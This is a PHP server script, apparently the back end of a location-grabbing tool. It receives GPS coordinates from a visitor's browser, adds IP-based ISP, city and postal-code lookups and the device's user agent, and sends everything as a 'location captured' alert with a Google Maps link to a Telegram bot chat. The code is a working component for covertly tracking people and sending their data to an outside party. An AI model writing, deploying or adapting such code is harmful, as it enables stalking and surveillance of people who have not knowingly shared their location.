<?php
// send.php
require_once 'config.php';

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

$input = json_decode(file_get_contents('php://input'), true);

if (!$input) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'No data']);
    exit;
}

$lat = $input['latitude'] ?? null;
$lon = $input['longitude'] ?? null;
$accuracy = $input['accuracy'] ?? null;
$ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
$timestamp = date('Y-m-d H:i:s');

// Ambil info ISP via ip-api
$ispInfo = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,country,regionName,city,district,zip,isp,org,as,query");
$ispData = json_decode($ispInfo, true);

$mapsLink = ($lat && $lon) ? "https://www.google.com/maps?q={$lat},{$lon}" : 'Tidak tersedia';

$message = "📍 *LOKASI TERTANGKAP*\n\n";
$message .= "🕐 *Waktu:* {$timestamp}\n";
$message .= "🌐 *IP:* `{$ip}`\n";
$message .= "📡 *ISP:* " . ($ispData['isp'] ?? 'Unknown') . "\n";
$message .= "🏢 *Org:* " . ($ispData['org'] ?? 'Unknown') . "\n";
$message .= "🌍 *Negara:* " . ($ispData['country'] ?? 'Unknown') . "\n";
$message .= "🗺️ *Provinsi:* " . ($ispData['regionName'] ?? 'Unknown') . "\n";
$message .= "🏙️ *Kota/Kab:* " . ($ispData['city'] ?? 'Unknown') . "\n";
$message .= "📮 *Kode Pos:* " . ($ispData['zip'] ?? 'Unknown') . "\n";
$message .= "📌 *Koordinat:* {$lat}, {$lon}\n";
$message .= "🎯 *Akurasi:* {$accuracy} meter\n";
$message .= "📱 *Device:* " . substr($userAgent, 0, 100) . "\n\n";
$message .= "🔗 [Buka di Google Maps]({$mapsLink})";

$url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendMessage";
$postData = [
    'chat_id' => CHAT_ID,
    'text' => $message,
    'parse_mode' => 'Markdown',
    'disable_web_page_preview' => false
];

$ch = curl_init($url);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$response = curl_exec($ch);
curl_close($ch);

echo json_encode(['status' => 'ok']);
?>